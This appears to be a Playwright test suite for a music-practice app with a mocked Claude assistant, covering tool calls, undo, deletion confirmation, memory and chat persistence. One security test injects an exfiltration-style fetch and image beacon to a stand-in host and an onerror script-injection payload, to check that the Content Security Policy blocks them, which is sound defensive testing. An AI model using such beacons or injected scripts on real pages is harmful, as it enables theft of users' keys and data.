import { readFileSync } from 'node:fs';
import { test, expect } from './app.js';
import { message, connect } from './claude.js';

const search = { query: null, type: 'tune', levels: ['familiar'], style: null, key: null, focus_only: null, not_played_in_days: null, sort: 'priority', limit: 5 };

async function mockApi(page) {
  const api = { requests: [], badKey: false, error: null };
  await page.route('https://api.anthropic.com/**', async (route) => {
    const req = route.request();
    const body = JSON.parse(req.postData());
    api.requests.push({ headers: req.headers(), body });
    // The real API's documented limits on strict tools (it answers 400 above them).
    const strict = (body.tools ?? []).filter((t) => t.strict); // (none for summing up the chat)
    const unions = strict.flatMap((t) => Object.values(t.input_schema.properties)).filter((p) => Array.isArray(p.type) || p.anyOf).length;
    const optional = strict.flatMap((t) => Object.keys(t.input_schema.properties).filter((k) => !t.input_schema.required.includes(k))).length;
    if (strict.length > 20 || unions > 16 || optional > 24) {
      return route.fulfill({ status: 400, contentType: 'application/json', body: JSON.stringify({ type: 'error', error: { type: 'invalid_request_error', message: 'Schema is too complex for compilation.' } }) });
    }
    if (api.error) return route.fulfill({ status: api.error.status, contentType: 'application/json', body: JSON.stringify({ type: 'error', error: api.error.body }) });
    if (api.badKey) {
      return route.fulfill({ status: 401, contentType: 'application/json', body: JSON.stringify({ type: 'error', error: { type: 'authentication_error', message: 'invalid x-api-key' } }) });
    }
    const last = body.messages[body.messages.length - 1];
    const results = Array.isArray(last.content) ? last.content.filter((c) => c.type === 'tool_result') : [];
    let reply;
    if (!results.length) {
      reply = message([{ type: 'text', text: 'Let me look at your library.' }, { type: 'tool_use', id: 'tu1', name: 'search_library', input: search }, { type: 'tool_use', id: 'tu2', name: 'get_today', input: {} }], 'tool_use');
    } else if (results.some((r) => r.tool_use_id === 'tu1')) {
      // Two it found that aren't in today's set already.
      const today = JSON.parse(results.find((r) => r.tool_use_id === 'tu2').content).items.map((i) => i.item_id);
      const found = JSON.parse(results.find((r) => r.tool_use_id === 'tu1').content).items.filter((i) => !today.includes(i.id));
      reply = message([
        { type: 'tool_use', id: 'tu3', name: 'add_to_today', input: { item: found[0].id, keys: null } },
        { type: 'tool_use', id: 'tu4', name: 'add_to_today', input: { item: found[1].id, keys: null } },
      ], 'tool_use');
    } else {
      reply = message([{ type: 'text', text: 'Added two tunes you know a little:\n- **Thing one**\n- **Thing two**' }], 'end_turn');
    }
    return route.fulfill({ status: 200, headers: { 'content-type': 'text/event-stream' }, body: reply });
  });
  return api;
}

test('the assistant changes today’s set, shows the cost, and can undo', async ({ page, ui }) => {
  const api = await mockApi(page);
  await ui.start();
  const before = await ui.cardTitles();
  await connect(page);
  await page.locator('[data-suggest]').first().click();

  await expect(page.locator('.changes li')).toHaveCount(2);
  await expect(page.locator('.changes li').first()).toContainText('to today’s set');
  await expect(page.locator('.tool-lines span')).toContainText(['Searched your library', 'Checked today’s set']);
  await expect(page.locator('.bot-text').last()).toContainText('Thing two');
  // The cost: one total for the day, not one for each reply; a new chat goes on with it.
  await expect(page.locator('#chat-cost')).toHaveText(/^· [\d.]+¢ today$/);
  await expect(page.locator('.chat-log')).not.toContainText('¢');

  // What was sent: model, fallbacks, tools, the user's key, the app state first.
  const q = api.requests[0];
  expect(q.body).toMatchObject({ model: 'claude-opus-5-5', fallbacks: 'default', output_config: { effort: 'medium' }, stream: true });
  // Its own queries, and the app's commands (the same ones its buttons run).
  const names = q.body.tools.map((t) => t.name);
  for (const n of ['search_library', 'get_today', 'add_to_today', 'remove_from_today', 'mark_played', 'update_item', 'delete_item', 'change_settings']) expect(names).toContain(n);
  expect(names).not.toContain('add_draft');
  expect(q.body.tools.every((t) => t.eager_input_streaming)).toBe(true);
  expect(q.headers['x-api-key']).toBe('sk-ant-test-1234');
  expect(q.headers['anthropic-beta']).toContain('server-side-fallback');
  expect(q.body.messages[0].content[0].text.startsWith('<app_state>')).toBe(true);
  // The history only grows: user, tool use, results, tool use, results.
  expect(api.requests[2].body.messages).toHaveLength(5);

  // Undo puts the set back, and the assistant is told next time.
  expect((await ui.cardTitles()).length).toBeGreaterThan(before.length);
  await page.click('[data-undo]');
  await expect(page.locator('.changes.undone')).toHaveCount(1);
  expect(await ui.cardTitles()).toEqual(before);
  await page.fill('#chat-text', 'thanks');
  await page.click('#chat-send');
  await expect.poll(() => api.requests.some((r) => JSON.stringify(r.body.messages.at(-1)).includes('I undid the changes'))).toBe(true);
});

test('no Undo for the assistant once you’ve changed things since', async ({ page, ui }) => {
  await mockApi(page);
  await ui.start();
  await connect(page);
  await page.locator('[data-suggest]').first().click();
  await expect(page.locator('[data-undo]')).toHaveCount(1);
  await ui.backdrop();
  await page.locator('.card .check').first().click(); // practice something
  await page.click('#talk');
  await expect(page.locator('.changes li')).toHaveCount(2);
  await expect(page.locator('[data-undo]')).toHaveCount(0);
  await ui.backdrop();
  await expect(page.locator('.card.done')).toHaveCount(1);
});

test('a rejected API key gets a clear message; spending shows in Settings', async ({ page, ui, pageErrors }) => {
  pageErrors.allow(/401/);
  const api = await mockApi(page);
  await ui.start();
  await connect(page);
  await page.locator('[data-suggest]').first().click();
  await expect(page.locator('.changes li')).toHaveCount(2);
  api.badKey = true;
  await page.click('#chat-new');
  await page.fill('#chat-text', 'hello');
  await page.click('#chat-send');
  await expect(page.locator('.chat-error')).toContainText('API key wasn’t accepted');
  await ui.backdrop();
  await ui.tab('settings');
  await expect(page.locator('#key-status')).toHaveText('Set (…1234)');
  await expect(page.locator('#spend-text')).toContainText('Today');
  await ui.expectNoSideScroll();
});

test('request errors show Anthropic’s explanation', async ({ page, ui, pageErrors }) => {
  pageErrors.allow(/400/);
  const api = await mockApi(page);
  await ui.start();
  await connect(page);

  api.error = { status: 400, body: { type: 'invalid_request_error', message: 'Your credit balance is too low to access the Anthropic API. Please go to Plans & Billing to upgrade or purchase credits.' } };
  await page.fill('#chat-text', 'hello');
  await page.click('#chat-send');
  await expect(page.locator('.chat-error').last()).toContainText('out of credit');

  api.error = { status: 400, body: { type: 'invalid_request_error', message: 'tools.0.input_schema: something is wrong' } };
  await page.fill('#chat-text', 'hello again');
  await page.click('#chat-send');
  await expect(page.locator('.chat-error').last()).toContainText('tools.0.input_schema: something is wrong');
});

test('deleting something with practice history waits for a tap; then it’s done, with Undo', async ({ page, ui }) => {
  await ui.start();
  await page.locator('.card:not(.b-exercise) .check').first().click(); // practiced: it has history
  const id = await page.locator('.card:not(.b-exercise)').first().getAttribute('data-item-id');
  const name = await page.locator('.card:not(.b-exercise) h2').first().textContent();
  await page.route('https://api.anthropic.com/**', async (route) => {
    const body = JSON.parse(route.request().postData());
    const last = body.messages.at(-1);
    const answered = Array.isArray(last.content) && last.content.some((c) => c.type === 'tool_result');
    return route.fulfill({ status: 200, headers: { 'content-type': 'text/event-stream' }, body: answered
      ? message([{ type: 'text', text: 'Tap Yes to delete it.' }], 'end_turn')
      : message([{ type: 'tool_use', id: 'd1', name: 'delete_item', input: { item: id } }], 'tool_use') });
  });
  await connect(page);
  await page.fill('#chat-text', `delete ${name}`);
  await page.click('#chat-send');
  await expect(page.locator('.confirm')).toContainText(`Delete ${name} and its 1 practice session?`);
  expect((await ui.saved()).state.items.some((t) => t.id === id)).toBe(true); // not yet
  await page.click('.confirm [data-confirm]');
  await expect(page.locator('.confirm')).toContainText('Done');
  await expect.poll(async () => (await ui.saved()).state.items.some((t) => t.id === id)).toBe(false);
  await page.click('#toast button'); // Undo
  await expect.poll(async () => (await ui.saved()).state.items.some((t) => t.id === id)).toBe(true);
});

test('what the assistant remembers and its ideas: listed in Settings, to change, take off, and share', async ({ page, ui }) => {
  await page.addInitScript(() => {
    navigator.canShare = () => true;
    navigator.share = async ({ files }) => { window.shared = { name: files[0].name, text: await files[0].text() }; };
  });
  await page.route('https://api.anthropic.com/**', async (route) => {
    const last = JSON.parse(route.request().postData()).messages.at(-1);
    const answered = Array.isArray(last.content) && last.content.some((c) => c.type === 'tool_result');
    return route.fulfill({ status: 200, headers: { 'content-type': 'text/event-stream' }, body: answered
      ? message([{ type: 'text', text: 'I’ll do that from now on.' }], 'end_turn')
      : message([{ type: 'tool_use', id: 'r1', name: 'remember', input: { text: 'Plain exercises have no keys' } }, { type: 'tool_use', id: 'r2', name: 'suggest_improvement', input: { idea: 'A template for plain exercises' } }], 'tool_use') });
  });
  await ui.start();
  await connect(page);
  await page.fill('#chat-text', 'plain exercises have no keys, remember that');
  await page.click('#chat-send');
  await expect(page.locator('.changes li')).toHaveText('Remembered: “Plain exercises have no keys”');
  await expect(page.locator('.tool-lines')).toContainText('Noted an idea for the app');
  await ui.backdrop();
  await ui.tab('settings');
  await expect(page.locator('[data-open="memory"]')).toContainText('1 note · 1 idea');
  await page.click('[data-open="memory"]');
  await expect(page.locator('[data-memory]')).toHaveValue('Plain exercises have no keys');
  await page.locator('[data-memory]').fill('Plain exercises: no keys, 5 minutes');
  await page.locator('#memory-new').fill('“brg” means the bridge');
  await page.locator('#memory-new').blur();
  await expect(page.locator('[data-memory]')).toHaveCount(2);
  await expect(page.locator('#memory-new')).toHaveValue('');
  await page.click('#handoff');
  await expect.poll(() => page.evaluate(() => window.shared?.text)).toContain('- Plain exercises: no keys, 5 minutes');
  expect(await page.evaluate(() => window.shared.text)).toContain('- A template for plain exercises');
  await ui.expectNoSideScroll();
  await page.click('[data-drop]');
  await expect(page.locator('#ideas .wishes')).toHaveCount(0);
  await page.locator('[data-forget]').first().click();
  await expect(page.locator('[data-memory]')).toHaveCount(1);
  await expect.poll(async () => (await ui.saved()).state.memory.map((m) => m.text)).toEqual(['“brg” means the bridge']);
});

test('the page can’t send anything anywhere but Anthropic, or run a script written into it', async ({ page, ui, pageErrors }) => {
  pageErrors.allow(/Content Security Policy|Refused to|Failed to fetch/i);
  const sent = [];
  await page.route('https://elsewhere.example/**', (route) => { sent.push(route.request().url()); return route.fulfill({ body: 'ok' }); });
  await mockApi(page);
  await ui.start();
  const tried = await page.evaluate(async () => {
    const out = {};
    out.fetch = await fetch('https://elsewhere.example/?key=1').then(() => 'sent', () => 'refused');
    out.beacon = await new Promise((resolve) => {
      const img = new Image();
      img.onload = img.onerror = () => resolve('done');
      img.src = 'https://elsewhere.example/pixel.png?key=1';
    });
    const el = document.createElement('div');
    document.body.append(el);
    el.innerHTML = '<img src="nope" onerror="window.ranIt = true">';
    await new Promise((r) => setTimeout(r, 300));
    out.script = !!window.ranIt;
    return out;
  });
  expect(tried).toEqual({ fetch: 'refused', beacon: 'done', script: false });
  expect(sent).toEqual([]);
  await connect(page); // the assistant still works
  await page.locator('[data-suggest]').first().click();
  await expect(page.locator('.changes li')).toHaveCount(2);
});

test('the chat goes on after the app’s been closed, and the next day', async ({ page, ui }) => {
  const sent = [], summed = [];
  let answer = 'Slowly, in halves.';
  const reply = (route, text) => route.fulfill({ status: 200, headers: { 'content-type': 'text/event-stream' }, body: message([{ type: 'text', text }], 'end_turn') });
  await page.route('https://api.anthropic.com/**', async (route) => {
    const { system, messages } = JSON.parse(route.request().postData());
    if (system.startsWith('You keep the running summary')) { summed.push(messages); return reply(route, '**Still open**\n- They were to tell you how the bridge of Solar went.'); }
    sent.push(messages);
    if (answer === null) return; // (never answers)
    await route.fulfill({ status: 200, headers: { 'content-type': 'text/event-stream' }, body: message([{ type: 'text', text: answer }], 'end_turn') });
  });
  const ask = async (text) => { await expect(page.locator('#chat-send')).toHaveAttribute('aria-label', 'Send'); await page.fill('#chat-text', text); await page.click('#chat-send'); };
  const open = async () => { await page.goto('./manifest.webmanifest'); await page.goto('./'); await page.click('#talk'); };
  const texts = (messages) => messages.flatMap((m) => m.content.map((c) => c.text)).join('\n');
  const later = (hours) => page.evaluate((ms) => new Promise((done) => {
    const db = indexedDB.open('woodshed');
    db.onsuccess = () => {
      const s = db.result.transaction('kv', 'readwrite').objectStore('kv'), get = s.get('assistantChat');
      get.onsuccess = () => { const c = get.result; for (const e of c.entries) e.at -= ms; if (c.conv?.at) c.conv.at -= ms; s.put(c, 'assistantChat').onsuccess = () => { db.result.close(); done(); }; };
    };
  }), hours * 3600000);

  await ui.start();
  await connect(page);
  await ask('How do I practice the bridge?');
  await expect(page.locator('.bot-text')).toHaveText('Slowly, in halves.');
  await expect(page.locator('#chat-send')).toHaveAttribute('aria-label', 'Send');
  await page.waitForTimeout(200);
  // Closed and opened again soon: the same conversation, as it was.
  await open();
  await expect(page.locator('.msg')).toHaveCount(2);
  await expect(page.locator('.chat-empty')).toHaveCount(0);
  answer = 'Yes, the bridge.';
  await ask('And after that?');
  await expect(page.locator('.bot-text')).toHaveCount(2);
  expect(sent[1].slice(0, 1)).toEqual(sent[0]);
  expect(sent[1]).toHaveLength(3);
  await page.waitForTimeout(200);

  // The next day: a new conversation, told the last of it.
  await page.goto('./manifest.webmanifest');
  await later(26);
  await page.goto('./');
  await page.click('#talk');
  await expect(page.locator('.chat-day')).toHaveText(/Yesterday|\w{3}, \w{3} \d+/);
  answer = 'Good.';
  await ask('It went well');
  await expect(page.locator('.bot-text')).toHaveCount(3);
  await expect(page.locator('.chat-day')).toHaveCount(2);
  expect(sent[2]).toHaveLength(1);
  expect(texts(sent[2])).toMatch(/<earlier_chat>[^]*They: How do I practice the bridge\?[^]*You: Yes, the bridge\.\n<\/earlier_chat>/);
  await ui.expectNoSideScroll();

  // Closed partway through a reply: what they said is still there, and is handed on.
  answer = null;
  await ask('What about the ending?');
  await expect(page.locator('.typing')).toBeVisible();
  await page.waitForTimeout(200);
  await open();
  await expect(page.locator('.chat-error')).toHaveText('Cut off when the app closed.');
  answer = 'Here again.';
  await ask('Are you there?');
  await expect(page.locator('.bot-text').last()).toHaveText('Here again.');
  expect(texts(sent.at(-1))).toContain('They: What about the ending?');
  // A new chat starts afresh, under what's there; and all of it can be cleared.
  await expect(page.locator('#chat-send')).toHaveAttribute('aria-label', 'Send');
  await page.click('#chat-new');
  await expect(page.locator('.chat-empty')).toBeVisible();
  await expect(page.locator('.msg').first()).toBeAttached();
  await expect.poll(() => summed.length).toBe(1); // (what was said before it, summed up; not before there was enough, or a new chat)
  expect(texts(summed[0])).toContain('They: How do I practice the bridge?');
  await page.waitForTimeout(200);
  await ask('Something else');
  await expect(page.locator('.bot-text')).toHaveCount(5);
  expect(texts(sent.at(-1))).toMatch(/<earlier_chat>\nBefore, summed up \(to [^)]+\):\n\*\*Still open\*\*\n- They were to tell you[^<]*<\/earlier_chat>/);
  expect(texts(sent.at(-1))).not.toContain('They: How do I practice');
  await ui.backdrop();
  page.on('dialog', (d) => d.accept());
  await ui.tab('settings');
  await page.click('[data-open="memory"]');
  await page.click('#chat-summary > summary');
  await expect(page.locator('#chat-summary li')).toHaveText('They were to tell you how the bridge of Solar went.');
  await ui.expectNoSideScroll();
  await page.screenshot({ path: test.info().outputPath('memory.png') });
  await page.click('#chat-clear');
  await expect(page.locator('#toast')).toContainText('Chat cleared');
  await page.waitForTimeout(200);
  await open();
  await expect(page.locator('.msg')).toHaveCount(0);
  await ask('Hello');
  await expect(page.locator('.bot-text')).toHaveCount(1);
  expect(texts(sent.at(-1))).not.toContain('earlier_chat>');
});

test('the chat is in a backup: on a new phone the assistant goes on from it, and what’s said there stays', async ({ page, ui }) => {
  const sent = [];
  let answer = 'Slowly, in halves.';
  await page.route('https://api.anthropic.com/**', async (route) => {
    sent.push(JSON.parse(route.request().postData()).messages);
    await route.fulfill({ status: 200, headers: { 'content-type': 'text/event-stream' }, body: message([{ type: 'text', text: answer }], 'end_turn') });
  });
  const asked = [];
  page.on('dialog', (d) => { asked.push(d.message()); d.accept(); });
  const ask = async (text) => { await page.fill('#chat-text', text); await page.click('#chat-send'); await expect(page.locator('#chat-send')).toHaveAttribute('aria-label', 'Send'); };
  await ui.start();
  await connect(page);
  await ask('How do I practice the bridge?');
  await expect(page.locator('.msg')).toHaveCount(2);
  await ui.backdrop();
  await ui.tab('settings');
  const download = page.waitForEvent('download');
  await page.click('#export');
  const buffer = readFileSync(await (await download).path());
  expect(JSON.parse(buffer).chat.map((e) => e.text)).toEqual(['How do I practice the bridge?', 'Slowly, in halves.']);

  await page.goto('./manifest.webmanifest');
  await page.evaluate(() => new Promise((done) => { localStorage.clear(); indexedDB.deleteDatabase('woodshed').onsuccess = done; }));
  await ui.start();
  await connect(page);
  answer = 'Hello again.';
  await ask('I have a new phone');
  await ui.backdrop();
  await ui.tab('settings');
  const bring = async () => {
    await page.setInputFiles('#import', { name: 'b.json', mimeType: 'application/json', buffer });
    await expect(page.locator('#toast')).toContainText('Backup restored');
    await page.click('#talk');
  };
  await bring();
  expect(asked.at(-1)).toContain('Its chat with the assistant is added');
  const said = ['How do I practice the bridge?', 'Slowly, in halves.', 'I have a new phone', 'Hello again.'];
  await expect(page.locator('.msg.user p, .bot-text')).toHaveText(said);
  await ask('Where were we?');
  const last = sent.at(-1);
  expect(last).toHaveLength(1);
  expect(JSON.stringify(last)).toContain('Slowly, in halves.');
  expect((await ui.saved()).state.chat).toBeUndefined(); // (not in the practice data)
  // Brought in again, nothing's there twice.
  await ui.backdrop();
  await bring();
  await expect(page.locator('.msg')).toHaveCount(6);
});
